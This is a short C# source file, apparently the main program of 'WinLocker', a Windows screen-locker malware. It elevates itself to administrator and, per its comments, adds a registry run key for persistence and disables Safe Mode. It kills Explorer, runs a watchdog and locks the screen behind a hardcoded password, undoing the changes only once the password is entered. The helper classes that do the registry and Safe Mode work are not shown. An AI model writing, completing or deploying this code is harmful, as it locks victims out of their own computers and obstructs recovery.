using System;
using System.Diagnostics;
using System.Threading;
using System.Windows.Forms;

namespace WinLocker;

static class Program
{
    public const string PASSWORD = "4999283859393";

    [STAThread]
    static void Main()
    {
        if (!AdminHelper.IsAdmin())
        {
            AdminHelper.RelaunchAsAdmin();
            return;
        }

        // 1. registry swap + run key + safe mode lockdown
        RegistryGuard.Install();
        SafeModeGuard.Disable();

        // 2. kill explorer + watchdog
        SystemGuard.KillExplorer();
        SystemGuard.StartWatchdog();

        Application.EnableVisualStyles();
        Application.SetCompatibleTextRenderingDefault(false);

        // 3. boot animation -> locker
        using var boot = new BootForm();
        boot.ShowDialog();

        using var locker = new LockerForm();
        Application.Run(locker);

        // after correct password -> restore
        SystemGuard.StopWatchdog();
        RegistryGuard.Restore();
        SafeModeGuard.Restore();
        SystemGuard.RestartExplorer();
    }
}
